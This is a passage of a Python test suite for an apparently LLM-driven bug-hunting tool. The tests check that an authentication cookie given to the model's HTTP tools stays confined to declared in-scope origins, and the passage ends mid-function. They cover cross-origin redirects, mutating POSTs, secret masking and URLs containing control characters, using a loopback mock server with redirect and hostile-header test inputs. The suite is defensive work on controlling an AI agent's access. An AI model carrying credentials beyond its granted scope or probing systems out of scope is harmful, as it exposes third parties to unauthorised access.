"""BH73 (PLAN §BH73.8): the model's free-hunt eyes may carry ONE accounts.json identity, by
label, under a DOUBLE opt-in (``hunt --as <label>`` + a ``model_hunt_identities`` declaration),
and ONLY to the declared origins that are in scope.

Every assertion is about the ISOLATION of that identity: without opt-in nothing changes (the GET
artefact is byte-identical); with opt-in the header reaches ONLY the authorized-and-in-scope
origin; it never follows a cross-origin redirect, never travels to a second identity's origin,
and a manifestly mutating POST is still refused UNSENT. A loopback mock auth server (200 when the
expected Cookie is present, else 401) exercises the real egress; it gives up by itself and runs in
a daemon thread, so a regression is RED and never hangs.

Mutants killed (PLAN §BH73.8): M1 header without --as; M2 header out of scope; M3 scheme ignored;
M4 port ignored; M5 headers_for carries for any URL; M6 unknown label accepted; M7 missing
declaration => "everywhere"; M8 out-of-scope => exit 2 instead of drop; M9 mutating POST sent under
--as; M10 Content-Type overwritten by the identity; M11 a second identity resolved/carried; M12
follow_redirects forced True; M13 token in args/trajectory; M14 model_hunt_eyes(NO_IDENTITY) not
byte-identical; M15 the stderr count names a host. Control characters (PLAN §BH73.11): M16 guard
removed; M17 guard limited to tab/LF/CR; M18 DEL forgotten; M19 guard applied after ``urlsplit``,
on the hostname; M20 guard widened to U+0020.

Cookies the sites SET (PLAN §BH73.12, I1067-I1074): these mocks emit ``Set-Cookie``, and each leak
has its witness without identity, where the cookie does reach B. M21 shared jar left open; M22
``_trusted`` clients forgotten; M23 jar key without the port; M24 without the scheme; M25 no
harvest; M26 one jar for all origins; M27 the static value wins over the turned one; M28 jar
closed under NO_IDENTITY too; M29 one jar per eye; M30 policy set, jar not emptied; M31 jar
emptied, no policy; M32 ``cookie`` header name compared case-sensitively; M33 harvest on declared
origins only; M34 ``httpx.InvalidURL`` not caught; M35 jar key
without the exact host; M36 harvest on some statuses only.

The single gate (PLAN §BH73.13, I1075-I1087): every probe, not the eyes alone, goes through the
same predicate, with and without ``--as``. The witness is the probe on a bare ``SessionStore``,
which does reach B. M37 a lease that checks nothing; M38 union of the labels' origins instead of
the intersection; M39 one judgement per run; M40 sent anonymously instead of refused; M41
``gate.get`` lends outside a lease; M42 one lease for all runs; M43 the lent client's ``get`` goes
straight to the real one; M44 jar left open when lending; M45 jar closed when nothing is lent; M46
``auth_login`` without closing it; M47 ``auth_login`` keeps the former origins; M48 ``probe_idor``
not confined; M49 ``**deps.tools`` back in the CLI hunt; M50 the same over MCP; M51 ``validate``
without ``stop_on_withheld``; M52 a label that declares nothing is allowed the whole scope; M53
out of scope reported ``IDENTITY_NOT_DECLARED``; M54 the stderr line names a label; M55 a
declared origin judged on its root alone; M56 the leased client drops ``mutating``; M57
``auth_login`` closes the jar after the login; M58 ``auth_login`` admits the root of ``base``; M59
the MCP ``validate`` stops on any exception; M60 the headers go along to the client's own refusal.
What the model is SHOWN (PLAN §BH73.14, I1088-I1090): M61 nothing masked; M62 masked after the cut;
M63 the received cookies not masked; M64 only the last value of a rotated one; M65 the plain form
alone; M66 one layer of escaping removed, not several; M67 the model's own marker masked; M68 the
raw artefact masked; M69 http_probe left out; M70, M71 the text of a transport error left as it is
(eyes, probes); M72 the marker compared with the last request only; M73 ``location``, M74
``reason`` not masked; M75 ``body_truncated`` counted on the masked body; M76 half a value at the
end of a long body; M77 a word ``key="value"`` kept whole;
M78 the model's words compared as they were sent, escaped; M79 a value set before the model wrote
it; M80 one limit for all origins; M81 no limit to the cookies remembered; M82 nor to what is given
up at the end of a long body; M83 the error keeps its cause; M84 the login error left as it is;
M85 the identity itself readable once the model wrote it; M86 the FIRST cookies remembered; M87 a
cookie set again not made the latest.
"""

from __future__ import annotations

import ast
import base64
import contextlib
import html
import json
import os
import random
import re
import subprocess
import threading
import time
import tracemalloc
from dataclasses import replace
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace
from typing import Any, Final
from urllib.parse import parse_qs, parse_qsl, quote, unquote, urlencode, urlsplit

import httpx
import pytest

import test_cli_idor as idor_cli
import test_request_journal as journaled
import test_xbow_solver as xbow
from bughunter import cli, config
from bughunter.eval import xbow_solver
from bughunter.llm import CompletionRequest, CompletionResult
from bughunter.llm.model_card import load_model_card
from bughunter.mcp import McpRuntime, McpServer
from bughunter.mcp import runtime as mcp_runtime
from bughunter.orchestrator.tools_registry import (
    build_runtime_tools,
    hunter_tool_specs,
    tool_specs,
)
from bughunter.security import Decision, Halt, ScopeGuard, detect_scope_asset
from bughunter.security.policy import ExecutionPolicy
from bughunter.security.scope import parse_scope
from bughunter.tools.base import Identity, RunCtx, ScopeViolation, SessionStore
from bughunter.tools.http import HttpClient, HttpResponse, _ByOrigin
from bughunter.tools.identity_carrier import (
    MASKED,
    NO_IDENTITY,
    RECEIVED_MAX,
    SHOWN_CUT,
    SHOWN_MAX,
    IdentityCarrier,
    IdentityGate,
    IdentityOptInError,
    IdentityWithheld,
    _origin_key,
    identity_gate,
    model_hunt_eyes,
    resolve_identity_carrier,
)
from bughunter.tools.recon.http_fetch import FETCH_BODY_MAX, EvidenceRefTool, HttpFetch
from bughunter.tools.recon.http_probe import HttpProbe
from bughunter.tools.replay import replay_proof
from bughunter.tools.vuln.cmdi_probe import compute_markers
from bughunter.tools.vuln.cors_probe import CorsProbe
from bughunter.tools.vuln.idor_probe import IdorProbe
from bughunter.tools.vuln.ssti_probe import evaluate_template

SECRET: Final = "opA-secret-value-DO-NOT-LEAK"
COOKIE: Final = f"__Host-test={SECRET}"


# === a loopback mock auth server ==============================================================


class AuthSite:
    """200 when the request carries ``Cookie: __Host-test=…`` (else 401); ``?to=<url>`` makes it a
    302 to ``<url>`` (never followed by the client). Records every request it was really asked."""

    def __init__(self) -> None:
        self.asked: list[dict[str, Any]] = []
        asked = self.asked

        class Handler(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def _respond(self, body: bytes, cookie: str | None,
                         query: dict[str, list[str]]) -> None:
                if "to" in query:
                    self.send_response(302)
                    self.send_header("Location", query["to"][0])
                    payload = b""
                elif cookie == COOKIE:
                    self.send_response(200)
                    payload = body or b"authenticated: welcome\n"
                else:
                    self.send_response(401)
                    payload = b"login first\n"
                self.send_header("Content-Type", "text/plain")
                self.send_header("Content-Length", str(len(payload)))
                self.end_headers()
                if payload:
                    self.wfile.write(payload)

            def do_GET(self) -> None:
                cookie = self.headers.get("Cookie")
                query = parse_qs(urlsplit(self.path).query)
                asked.append({"method": "GET", "path": self.path, "cookie": cookie,
                              "content_type": self.headers.get("Content-Type"), "body": b""})
                self._respond(b"", cookie, query)

            def do_POST(self) -> None:
                length = int(self.headers.get("Content-Length", "0"))
                data = self.rfile.read(length)
                cookie = self.headers.get("Cookie")
                query = parse_qs(urlsplit(self.path).query)
                asked.append({"method": "POST", "path": self.path, "cookie": cookie,
                              "content_type": self.headers.get("Content-Type"), "body": data})
                self._respond(b"posted\n", cookie, query)

            def log_message(self, *_a: Any) -> None:
                pass

        self.server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        self.port: int = self.server.server_address[1]
        self.origin = f"http://127.0.0.1:{self.port}"
        self.key = ("http", "127.0.0.1", self.port)
        threading.Thread(target=self.server.serve_forever, args=(0.02,), daemon=True).start()

    def close(self) -> None:
        self.server.shutdown()
        self.server.server_close()


@pytest.fixture
def site() -> Any:
    opened: list[AuthSite] = []

    def start() -> AuthSite:
        opened.append(AuthSite())
        return opened[-1]

    yield start
    for one in opened:
        one.close()


@pytest.fixture(autouse=True)
def _fast(monkeypatch: pytest.MonkeyPatch) -> None:
    for name in list(os.environ):
        if name.startswith("BUGHUNTER_"):
            monkeypatch.delenv(name)
    monkeypatch.setenv("BUGHUNTER_RPS", "1000")


# === harness ==================================================================================


def _http(*assets: str) -> HttpClient:
    scope = parse_scope(json.dumps({"assets": list(assets), "exclusions": []}))
    return HttpClient(ScopeGuard(scope.assets, config.build_policy(scope)))


def _guard(*assets: str) -> ScopeGuard:
    scope = parse_scope(json.dumps({"assets": list(assets), "exclusions": []}))
    return ScopeGuard(scope.assets, config.build_policy(scope))


def _ctx(tmp_path: Path) -> RunCtx:
    return RunCtx(target="t", raw_dir=tmp_path / "raw", tool_output_max_tokens=10_000,
                  count_tokens=lambda s: len(s.split()))


def _carrier(site_: AuthSite, headers: dict[str, str] | None = None,
             label: str = "opA") -> IdentityCarrier:
    return IdentityCarrier(Identity(label, headers or {"Cookie": COOKIE}),
                           frozenset({site_.key}))


def _raw_head(res: Any) -> str:
    return Path(res.facts["raw_ref"]).read_bytes().split(b"\r\n\r\n", 1)[0].decode("utf-8")


# === I1054 opt-in explicite / byte-identique ==================================================


def test_i1054_no_optin_carries_no_header_and_get_artefact_is_byte_identical(
        site: Any, tmp_path: Path) -> None:
    here = site()
    ctx = _ctx(tmp_path)
    with _http(here.origin + "/") as http:
        guard = http._guard
        # NO_IDENTITY (the default) == the pre-BH73 build: no header, 401, GET head has no
        # request-metadata and no Cookie line (M1, M14).
        res = HttpFetch(http, NO_IDENTITY).run({"url": here.origin + "/api/session"}, guard, ctx)
    assert res.facts["status"] == 401
    assert here.asked[-1]["cookie"] is None
    head = _raw_head(res)
    assert "Cookie" not in head and "X-Bughunter-Req" not in head
    # NO_IDENTITY carries nothing for ANY url; model_hunt_eyes reuses probe_inner as-is.
    assert NO_IDENTITY.headers_for(here.origin + "/") is None
    inner = HttpProbe(_http(here.origin + "/"))
    eyes = model_hunt_eyes(_http(here.origin + "/"), inner, NO_IDENTITY)
    probe_eye, fetch_eye = eyes["http_probe"], eyes["http_fetch"]
    assert isinstance(probe_eye, EvidenceRefTool) and isinstance(fetch_eye, HttpFetch)
    assert probe_eye._inner is inner  # the exact object, untouched
    assert fetch_eye._identity is NO_IDENTITY


def test_i1054_default_constructed_eyes_match_the_pre_bh73_signature(site: Any) -> None:
    http = _http(site().origin + "/")
    assert HttpFetch(http)._identity is NO_IDENTITY
    assert HttpProbe(http)._identity is NO_IDENTITY
    http.close()


# === I1055 identité portée vers une origine autorisée ET en scope =============================


def test_i1055_optin_in_scope_origin_sends_the_cookie_and_the_probe_runs(
        site: Any, tmp_path: Path) -> None:
    here = site()
    ctx = _ctx(tmp_path)
    carrier = _carrier(here)
    with _http(here.origin + "/") as http:
        guard = http._guard
        fetch = HttpFetch(http, carrier)
        res = fetch.run({"url": here.origin + "/api/session"}, guard, ctx)
        assert res.facts["status"] == 200
        assert here.asked[-1]["cookie"] == COOKIE
        # the eyes built by model_hunt_eyes carry the identity on http_probe too (inert recon).
        eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
        probe_res = eyes["http_probe"].run({"url": here.origin + "/api/session"}, guard, ctx)
        assert probe_res.facts["status"] == 200
        assert here.asked[-1]["cookie"] == COOKIE
    assert carrier.headers_for(here.origin + "/api/session") == {"Cookie": COOKIE}


# === I1056 jamais hors scope ==================================================================


def test_i1056_out_of_scope_declared_origin_is_dropped_and_never_carried(
        site: Any, capsys: pytest.CaptureFixture[str]) -> None:
    here, away = site(), site()  # only `here` is in scope
    sessions = SessionStore()
    sessions.set(Identity("opA", {"Cookie": COOKIE}))
    accounts = {"identities": {"opA": {"Cookie": COOKIE}},
                "model_hunt_identities": {"opA": [here.origin + "/", away.origin + "/"]}}
    guard = _guard(here.origin + "/")
    carrier = resolve_identity_carrier("opA", sessions, accounts, guard.covers_url)
    assert carrier.allowed == frozenset({here.key})  # away dropped, scope wins
    assert carrier.headers_for(away.origin + "/") is None  # never carried out of scope (M2)
    assert carrier.headers_for(here.origin + "/") == {"Cookie": COOKIE}
    err = capsys.readouterr().err
    assert "1 declared origin(s) out of scope" in err  # a count is reported
    assert "127.0.0.1" not in err and str(away.port) not in err  # never a host (M15)


# === I1057 pas de fuite par redirect cross-origin =============================================


def test_i1057_cross_origin_redirect_is_not_followed_and_carries_no_identity(
        site: Any, tmp_path: Path) -> None:
    here, away = site(), site()
    ctx = _ctx(tmp_path)
    carrier = _carrier(here)  # allowed = {here}
    with _http(here.origin + "/", away.origin + "/") as http:
        guard = http._guard
        res = HttpFetch(http, carrier).run(
            {"url": f"{here.origin}/go?to={away.origin}/stolen"}, guard, ctx)
    assert res.facts["status"] == 302
    assert not away.asked  # the redirect target was never contacted (M12: follow_redirects False)
    # a fresh request toward the redirect target re-checks the origin: away is not in `allowed`.
    assert carrier.headers_for(f"{away.origin}/stolen") is None


# === I1058 pas de fuite cross-identité ========================================================


def test_i1058_only_the_named_identity_is_resolved_and_carried(site: Any) -> None:
    here, other = site(), site()
    sessions = SessionStore()
    sessions.set(Identity("opA", {"Cookie": COOKIE}))
    sessions.set(Identity("opB", {"Cookie": "__Host-test=opB-secret"}))
    accounts = {"identities": {"opA": {"Cookie": COOKIE}, "opB": {"Cookie": "x"}},
                "model_hunt_identities": {"opA": [here.origin + "/"]}}
    guard = _guard(here.origin + "/", other.origin + "/")
    carrier = resolve_identity_carrier("opA", sessions, accounts, guard.covers_url)
    assert carrier.identity is not None and carrier.identity.label == "opA"
    assert carrier.allowed == frozenset({here.key})
    assert carrier.headers_for(other.origin + "/") is None  # opB's origin never carries opA (M11)
    # opB has no declaration => it can never be opted in.
    with pytest.raises(IdentityOptInError):
        resolve_identity_carrier("opB", sessions, accounts, guard.covers_url)


# === I1059 POST mutant refusé non envoyé, même avec --as ======================================


@pytest.mark.parametrize("carrier_of", ["opt-in", "none"])
def test_i1059_mutating_post_is_refused_unsent_with_or_without_optin(
        carrier_of: str, site: Any, tmp_path: Path) -> None:
    here = site()
    ctx = _ctx(tmp_path)
    carrier = _carrier(here) if carrier_of == "opt-in" else NO_IDENTITY
    with _http(here.origin + "/") as http:
        guard = http._guard
        res = HttpFetch(http, carrier).run(
            {"url": here.origin + "/api/login", "method": "POST", "content_type": "form",
             "body": {"user": "x", "pass": "y"}}, guard, ctx)
    assert res.facts["mutating_refused"] is True
    assert not here.asked  # not one byte sent (M9)


# === I1060 résolution — exit 2 et le scope gagne ==============================================


def _sessions_opA() -> SessionStore:
    s = SessionStore()
    s.set(Identity("opA", {"Cookie": COOKIE}))
    return s


def _accounts(label: str, decl: object) -> dict[str, object]:
    out: dict[str, object] = {"identities": {"opA": {}}}
    if decl != "__absent__":
        out["model_hunt_identities"] = {label: decl}
    return out


@pytest.mark.parametrize(("label", "decl"), [
    ("ghost", ["http://127.0.0.1/"]),  # unknown label (M6)
    ("opA", "__absent__"),             # no model_hunt_identities at all (M7)
    ("opA", []),                       # empty list
    ("opA", ["ftp://h/"]),             # not an http(s) URL
    ("opA", ["not a url"]),            # not a URL
    ("opA", [123]),                    # not a string
])
def test_i1060_unusable_optin_raises_identity_opt_in_error(
        label: str, decl: object) -> None:
    with pytest.raises(IdentityOptInError) as caught:
        resolve_identity_carrier(label, _sessions_opA(), _accounts(label, decl), lambda _u: True)
    message = str(caught.value)
    assert SECRET not in message and label not in message  # fixed message, no value/secret


def test_i1060_all_origins_out_of_scope_leaves_an_empty_carrier_and_continues(
        capsys: pytest.CaptureFixture[str]) -> None:
    accounts = {"identities": {"opA": {}},
                "model_hunt_identities": {"opA": ["http://a.test/", "http://b.test/"]}}
    carrier = resolve_identity_carrier("opA", _sessions_opA(), accounts, lambda _u: False)
    assert carrier.allowed == frozenset()  # M8: dropped, NOT raised
    assert carrier.headers_for("http://a.test/") is None
    assert "2 declared origin(s) out of scope" in capsys.readouterr().err


# === I1061 le token reste un LABEL ============================================================


def test_i1061_the_token_value_never_appears_in_summary_facts_or_raw(
        site: Any, tmp_path: Path) -> None:
    here = site()
    ctx = _ctx(tmp_path)
    carrier = _carrier(here)
    with _http(here.origin + "/") as http:
        guard = http._guard
        res = HttpFetch(http, carrier).run({"url": here.origin + "/api/session"}, guard, ctx)
    assert res.facts["status"] == 200  # the cookie WAS carried (control)
    assert SECRET not in res.summary
    assert SECRET not in json.dumps(res.facts)
    assert SECRET not in Path(res.facts["raw_ref"]).read_bytes().decode("utf-8", "replace")


# === I1062 scope/débit inchangés ==============================================================


def test_i1062_scope_wins_and_the_rate_is_the_same_with_or_without_optin(
        site: Any, tmp_path: Path) -> None:
    here, away = site(), site()
    ctx = _ctx(tmp_path)
    # a URL out of scope is refused by the guard whether or not an identity is opted in.
    for carrier in (NO_IDENTITY, _carrier(here)):
        with _http(here.origin + "/") as http:
            guard = http._guard
            before = http.sent_count
            res = HttpFetch(http, carrier).run({"url": here.origin + "/api/session"}, guard, ctx)
            assert res.facts["status"] in (200, 401)
            assert http.sent_count == before + 1  # same debit
            assert HttpFetch.category == "ACTIVE_SCANNING"  # same category
            with pytest.raises(ScopeViolation):  # the scope gates egress, identity or not
                HttpFetch(http, carrier).run({"url": away.origin + "/x"}, guard, ctx)


# === headers_for: scheme + effective port (M3, M4, M5) ========================================


def test_headers_for_is_scheme_and_port_exact() -> None:
    ident = Identity("opA", {"Cookie": COOKIE})
    carrier = IdentityCarrier(ident, frozenset({("https", "h.test", 8443)}))
    assert carrier.headers_for("https://h.test:8443/x?y") == {"Cookie": COOKIE}
    assert carrier.headers_for("http://h.test:8443/") is None    # M3: scheme matters
    assert carrier.headers_for("https://h.test:443/") is None    # M4: port matters
    assert carrier.headers_for("https://h.test/") is None        # default 443 != 8443
    assert carrier.headers_for("https://other.test:8443/") is None
    assert carrier.headers_for("not a url") is None


def test_headers_for_defaults_ports_and_canonicalises_ipv6() -> None:
    ident = Identity("opA", {"Cookie": COOKIE})
    https = IdentityCarrier(ident, frozenset({("https", "h.test", 443)}))
    assert https.headers_for("https://h.test/") == {"Cookie": COOKIE}
    assert https.headers_for("https://H.TEST:443/") == {"Cookie": COOKIE}
    v6 = IdentityCarrier(ident, frozenset({("https", "2001:db8::1", 8443)}))
    assert v6.headers_for("https://[2001:DB8:0::1]:8443/") == {"Cookie": COOKIE}
    assert v6.headers_for("https://[2001:db8::1]/") is None  # default 443 != 8443


def test_origin_key_rejects_non_http_and_empty_host() -> None:
    assert _origin_key("http://h.test:8080/a") == ("http", "h.test", 8080)
    assert _origin_key("HTTPS://H.Test/") == ("https", "h.test", 443)
    assert _origin_key("http://h.test/") == ("http", "h.test", 80)
    for bad in ("ftp://h/", "file:///x", "not a url", "", "http:///nohost"):
        assert _origin_key(bad) is None


# === I1064-I1066 ASCII control characters (PLAN §BH73.11) =====================================

_CONTROLS: Final = [chr(c) for c in (*range(0x20), 0x7F)]
# ``{}`` = where the character goes; without it, every URL has the key ("http", "h.test", 81).
_PLACES: Final = {
    "leading": "{}http://u:p@h.test:81/a?q=1#f",
    "scheme": "ht{}tp://u:p@h.test:81/a?q=1#f",
    "userinfo": "http://u{}:p@h.test:81/a?q=1#f",
    "host": "http://u:p@h.te{}st:81/a?q=1#f",
    "port": "http://u:p@h.test:8{}1/a?q=1#f",
    "path": "http://u:p@h.test:81/a{}?q=1#f",
    "query": "http://u:p@h.test:81/a?q={}1#f",
    "fragment": "http://u:p@h.test:81/a?q=1#f{}",
}
_CLEAN: Final = "http://u:p@h.test:81/a?q=1#f"
_CLEAN_KEY: Final = ("http", "h.test", 81)
_REFUSED_ORIGIN: Final = "--as: a declared 'model_hunt_identities' origin is not an http(s) URL"


def _dirty_urls() -> list[str]:
    assert len(_CONTROLS) == 33 and len(_PLACES) == 8
    assert all(shape.format("") == _CLEAN for shape in _PLACES.values())
    return [shape.format(ch) for ch in _CONTROLS for shape in _PLACES.values()]


def test_i1064_a_control_character_anywhere_yields_no_key_and_no_header() -> None:
    carrier = IdentityCarrier(Identity("opA", {"Cookie": COOKIE}), frozenset({_CLEAN_KEY}))
    assert _origin_key(_CLEAN) == _CLEAN_KEY  # control: the clean form IS allowed
    assert carrier.headers_for(_CLEAN) == {"Cookie": COOKIE}
    urls = _dirty_urls()
    assert [u for u in urls if _origin_key(u) is not None] == []
    assert [u for u in urls if carrier.headers_for(u) is not None] == []


def test_i1064_the_eyes_hand_no_identity_to_the_client_for_a_control_character(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Observed on the ``headers=`` handed to ``HttpClient.request``, replaced by a spy: the scope
    and httpx both refuse these URLs already, so a server would see nothing even without the
    guard. ``http_fetch``'s own POST refusal rejects them all too (they carry a userinfo): it is
    neutralised for the same reason, so every call reaches the spy."""
    handed: list[tuple[str, str, dict[str, str] | None]] = []

    def spy(self: HttpClient, method: str, url: str, category: str, *,
            headers: dict[str, str] | None = None, mutating: bool = False,
            content: bytes | None = None) -> HttpResponse:
        handed.append((method, url, headers))
        return HttpResponse(200, "OK", {"Content-Type": "text/plain"}, b"ok", url, None, 1)

    monkeypatch.setattr(HttpClient, "request", spy)
    monkeypatch.setattr("bughunter.tools.recon.http_fetch.is_safe_read_url", lambda _u: True)
    carrier = IdentityCarrier(Identity("opA", {"Cookie": COOKIE}), frozenset({_CLEAN_KEY}))
    form = {"Content-Type": "application/x-www-form-urlencoded"}
    ctx = _ctx(tmp_path)
    with _http("http://h.test:81/") as http:
        eyes = model_hunt_eyes(http, HttpProbe(http), carrier)

        def through_the_eyes(url: str) -> list[tuple[str, str, dict[str, str] | None]]:
            handed.clear()
            eyes["http_fetch"].run({"url": url}, http._guard, ctx)
            eyes["http_fetch"].run({"url": url, "method": "POST", "content_type": "form",
                                    "body": {"q": "x"}}, http._guard, ctx)
            eyes["http_probe"].run({"url": url}, http._guard, ctx)
            return list(handed)

        # positive control: same spy, clean URL => each of the three calls carries the Cookie.
        assert through_the_eyes(_CLEAN) == [
            ("GET", _CLEAN, {"Cookie": COOKIE}),
            ("POST", _CLEAN, {"Cookie": COOKIE, **form}),
            ("GET", _CLEAN, {"Cookie": COOKIE})]
        wrong = [url for url in _dirty_urls() if through_the_eyes(url) != [
            ("GET", url, None), ("POST", url, form), ("GET", url, None)]]
    assert wrong == []


def test_i1065_a_declared_origin_with_a_control_character_is_refused() -> None:
    def resolve(*declared: str) -> IdentityCarrier:
        return resolve_identity_carrier(
            "opA", _sessions_opA(), _accounts("opA", list(declared)), lambda _u: True)

    assert resolve(_CLEAN).allowed == frozenset({_CLEAN_KEY})  # control: the clean form is usable
    accepted: list[tuple[str, ...]] = []
    for url in _dirty_urls():
        # alone, and beside a valid origin on either side: one bad origin refuses the opt-in
        for declared in ((url,), (_CLEAN, url), (url, _CLEAN)):
            try:
                resolve(*declared)
            except IdentityOptInError as exc:
                assert str(exc) == _REFUSED_ORIGIN  # fixed: no origin, no label, no secret
            else:
                accepted.append(declared)
    assert accepted == []


def test_i1066_without_a_control_character_the_key_is_unchanged() -> None:
    """LITERAL keys, measured on 718d4e3 (before the guard)."""
    keys: dict[str, tuple[str, str, int] | None] = {
        "http://h/": ("http", "h", 80),
        "https://h/": ("https", "h", 443),
        "http://h:/": ("http", "h", 80),
        "http://h:81/a": ("http", "h", 81),
        "http://h:443/": ("http", "h", 443),
        "https://h:80/": ("https", "h", 80),
        "https://h:8443": ("https", "h", 8443),
        "HTTP://H.Test:81/A?B#C": ("http", "h.test", 81),
        "https://[2001:DB8:0::1]/": ("https", "2001:db8::1", 443),
        "http://[::1]:81/": ("http", "::1", 81),
        "http://user:pw@h:81/": ("http", "h", 81),
        "http://a@b@h:81/": ("http", "h", 81),
        "http://\u00c9.test:81/": ("http", "\u00e9.test", 81),
        "http://h:81/\u00e9": ("http", "h", 81),
        "http://xn--9ca.test/": ("http", "xn--9ca.test", 80),
        # percent-encoded controls are plain text here
        "http://h:81/%09x": ("http", "h", 81),
        "http://h:81/%00": ("http", "h", 81),
        "http://%09h:81/": ("http", "%09h", 81),
        # the neighbours of the refused range: U+0020, U+007E, U+0080, U+0085
        "http://h:81/ x": ("http", "h", 81),
        "http://h:81/~": ("http", "h", 81),
        "http://h:81/\x80": ("http", "h", 81),
        "http://h:81/\x85": ("http", "h", 81),
        "http://h\x85:81/": ("http", "h\x85", 81),
        # already refused
        "ftp://h/": None,
        "http:///p": None,
        "http://:81/": None,
        "http://h:x/": None,
        "http://h:65536/": None,
        "http://[::1/": None,
        "//h:81/": None,
        "": None,
    }
    assert {url: _origin_key(url) for url in keys} == keys


# === Content-Type precedence over the identity (M10) ==========================================


def test_i1055_identity_never_overrides_content_type_on_a_benign_post(
        site: Any, tmp_path: Path) -> None:
    here = site()
    ctx = _ctx(tmp_path)
    carrier = _carrier(here, headers={"Cookie": COOKIE, "Content-Type": "application/evil"})
    with _http(here.origin + "/") as http:
        guard = http._guard
        res = HttpFetch(http, carrier).run(
            {"url": here.origin + "/api/search", "method": "POST", "content_type": "form",
             "body": {"q": "x"}}, guard, ctx)
    assert res.facts["status"] == 200
    sent = here.asked[-1]
    assert sent["method"] == "POST"
    assert sent["cookie"] == COOKIE  # the identity WAS carried
    assert sent["content_type"] == "application/x-www-form-urlencoded"  # not application/evil


# === model_hunt_eyes with an identity wraps a fresh identity-bearing probe =====================


def test_model_hunt_eyes_with_identity_builds_identity_bearing_eyes(site: Any) -> None:
    here = site()
    carrier = _carrier(here)
    with _http(here.origin + "/") as http:
        eyes = model_hunt_eyes(http, HttpProbe(http), carrier)
        probe_eye, fetch_eye = eyes["http_probe"], eyes["http_fetch"]
        assert isinstance(probe_eye, EvidenceRefTool) and isinstance(fetch_eye, HttpFetch)
        inner = probe_eye._inner
        assert isinstance(inner, HttpProbe)
        assert inner._identity is carrier     # a NEW HttpProbe, not reused
        assert fetch_eye._identity is carrier


# === CLI wiring: the double opt-in, end to end ================================================


class _Counter:
    source = "server"

    def count(self, text: str) -> int:
        return len(text.split())


class _Brain:
    """Deterministic stand-in LLM: fetch the first in-scope URL it is shown, then finish."""

    def __init__(self, url: str) -> None:
        self._url = url

    def complete(self, req: CompletionRequest) -> CompletionResult:
        done = any(m.role == "user" and m.content.startswith("OBSERVATION:") for m in req.messages)
        action: dict[str, object] = (
            {"tool": "final", "args": {}} if done
            else {"tool": "http_fetch", "args": {"url": self._url}})
        return CompletionResult(
            text=json.dumps({"thought": "t", "action": action}),
            prompt_tokens=5, completion_tokens=5, finish_reason="stop", tool_calls=None)


CARD: Final = "tests/fixtures/offline-card.yaml"


def _workspace(tmp_path: Path, mp: pytest.MonkeyPatch, here: AuthSite,
               model_hunt_identities: object = "__absent__") -> str:
    target = "127.0.0.1"
    mp.setenv("BUGHUNTER_STATE_DIR", str(tmp_path / "state"))
    mp.setattr(cli, "make_provider", lambda card: _Brain(here.origin + "/api/session"))
    mp.setattr(cli, "make_counter", lambda card, provider=None: _Counter())
    folder = config.target_dir(target)
    folder.mkdir(parents=True, exist_ok=True)
    config.scope_path(target).write_text(
        json.dumps({"assets": [here.origin + "/"], "exclusions": []}), "utf-8")
    accounts: dict[str, object] = {"identities": {"opA": {"Cookie": COOKIE}}}
    if model_hunt_identities != "__absent__":
        accounts["model_hunt_identities"] = model_hunt_identities
    (folder / "accounts.json").write_text(json.dumps(accounts), "utf-8")
    return target


def test_cli_without_as_the_model_sends_no_identity(
        site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    here = site()
    target = _workspace(tmp_path, monkeypatch, here, {"opA": [here.origin + "/"]})
    assert cli.main([
        "--model", CARD, "hunt", target, "--goal", f"fetch {here.origin}/api/session",
        "--max-steps", "2"]) == 0
    assert here.asked and all(a["cookie"] is None for a in here.asked)  # M1: unchanged


def test_cli_with_as_the_model_reaches_the_authenticated_surface(
        site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    here = site()
    target = _workspace(tmp_path, monkeypatch, here, {"opA": [here.origin + "/"]})
    assert cli.main([
        "--model", CARD, "hunt", target, "--as", "opA",
        "--goal", f"fetch {here.origin}/api/session", "--max-steps", "2"]) == 0
    assert here.asked and any(a["cookie"] == COOKIE for a in here.asked)  # 200 surface reached
    assert all(a["cookie"] in (None, COOKIE) for a in here.asked)


@pytest.mark.parametrize(("label", "decl"), [
    ("nolabel", {"opA": ["http://127.0.0.1/"]}),  # unknown label (M6)
    ("opA", "__absent__"),                          # no declaration (M7)
    ("opA", {"opA": []}),                           # empty declaration
])
def test_cli_unusable_optin_exits_2(
        label: str, decl: object, site: Any, tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]) -> None:
    here = site()
    target = _workspace(tmp_path, monkeypatch, here, decl)
    code = cli.main([
        "--model", CARD, "hunt", target, "--as", label,
        "--goal", f"fetch {here.origin}/api/session", "--max-steps", "2"])
    assert code == 2
    assert not here.asked  # refused before any hunt request
    assert "--as:" in capsys.readouterr().err and SECRET not in capsys.readouterr().out


@pytest.mark.parametrize("shape", ["{o}\t/", "\x01{o}/", "{o}/\x7f"])
def test_i1065_cli_a_declared_origin_with_a_control_character_exits_2(
        shape: str, site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str]) -> None:
    here = site()
    target = _workspace(tmp_path, monkeypatch, here,
                        {"opA": [here.origin + "/", shape.format(o=here.origin)]})
    code = cli.main([
        "--model", CARD, "hunt", target, "--as", "opA",
        "--goal", f"fetch {here.origin}/api/session", "--max-steps", "2"])
    assert code == 2
    assert not here.asked  # refused before any request, though the first origin is valid
    out, err = capsys.readouterr()
    assert _REFUSED_ORIGIN in err
    assert SECRET not in out + err and "opA" not in err and str(here.port) not in err


def test_cli_declared_but_out_of_scope_continues_without_identity(
        site: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
        capsys: pytest.CaptureFixture[str]) -> None:
    here, away = site(), site()
    target = _workspace(tmp_path, monkeypatch, here, {"opA": [away.origin + "/"]})
    code = cli.main([
        "--model", CARD, "hunt", target, "--as", "opA",
        "--goal", f"fetch {here.origin}/api/session", "--max-steps", "2"])
    assert code == 0  # the scope wins, the run continues carrying nothing
    assert here.asked and all(a["cookie"] is None for a in here.asked)
    assert "1 declared origin(s) out of scope" in capsys.readouterr().err


def test_cli_injected_transport_is_never_needed_control(
